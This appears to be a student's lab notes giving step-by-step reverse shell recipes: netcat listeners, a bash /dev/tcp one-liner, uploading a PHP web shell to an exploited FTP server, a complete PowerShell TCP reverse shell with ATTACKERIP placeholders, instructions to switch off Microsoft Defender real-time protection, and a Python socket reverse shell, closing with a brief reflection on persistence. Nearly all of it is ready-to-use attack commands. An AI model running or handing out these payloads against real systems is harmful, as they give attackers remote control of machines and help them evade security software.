
_i._ On your machine **create an nc listener** with a **random un-utilized port** that is not currently in use by a service. 

```nc -nlvp <port_number>```

## Bash Reverse Shell - Kali Linux

_ii._ Run  **this command** on the target machine: 

```/bin/bash -i >& /dev/tcp/<ip_address>/<port_number> ->&1```

- Port is the _earlier specified port_ that you _created the listener on._ 

- <ip_address> IP of the machine with the _nc listener active_. 

_iii._ A **live nc session** should have appeared, and the reverse shell is in effect. 

## Web Reverse Shell - Kali Linux

_i._ On your machine create an nc listener with a _random un-utilized port_ that is **not currently in use by a service**. 

- _You can end and then restart the first one we did._ 

```nc -nlvp <port_number>```

_ii._ _Find and create a local copy_ of the reverse shell found in _/usr/share/webshells/php/_. 

_iii._ Open the copied file, and scroll through the contents, looking for where to **insert an IP and PORT**

- IP should be the machine with the listener

- PORT should be the port the listener is listening on.

_iv._ Save and quit, and upload the file to the target's exploited FTP server. 

_v._ Access the file via the browser, you should have a connection via the listener.

## Windows Powershell Reverse Shell

_i._ On your machine create an nc listener with a random un-utilized port that is not currently in use by a service. You can end and then restart the first one we did. 

```nc -nlvp <port_number>```

_ii._ Now, on the Windows box, disable Microsoft Defender. 

_iii._ You can do so by doing the following

- Search for Windows Security

- In Windows Security select Virus and Threat Protection

- In here turn Real-Time Protection off

- It should now be disabled. 

_iv._ Still on the windows box, paste this command to the CMD, DO NOT hit enter yet.

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

_v._ Change the following in the command:

ATTACKERIP = IP using listener

ATTACKERPORT = Port listener is on

_vi._ Once the above command has the correct IP and PORT, AND Windows Defender is disabled, run the command. An nc listener prompt should be opened. 

## Python Reverse Shell

Source: [Here](https://oscp.infosecsanyam.in/shells/linux-reverse-shell-one-liner)

_i._ On your machine create an nc listener with a random un-utilized port that is not currently in use by a service. You can end and then restart the first one we did. 

```nc -nlvp <port_number>```

_ii._ Then on the target machine, run the following python script, DO NOT HIT ENTER 

```python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip_address>",<port_number>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'```

_iii._ Change the following in the command:

<ip_address> IP of the machine running the listener

<port_number> Port that is being listened on

**Reflection**

_I find the use case for this highly interesting. It seems like an effective form of persistence, especially given the option to encrypt reverse shell data. It was intriguing to see the different variants of reverse shells in the source listed above, all the while sticking to the same principles of using a listener and specifying an IP and PORT. I can easily see why reverse shells are often utilized and can be a tricky form of attack to catch onto._
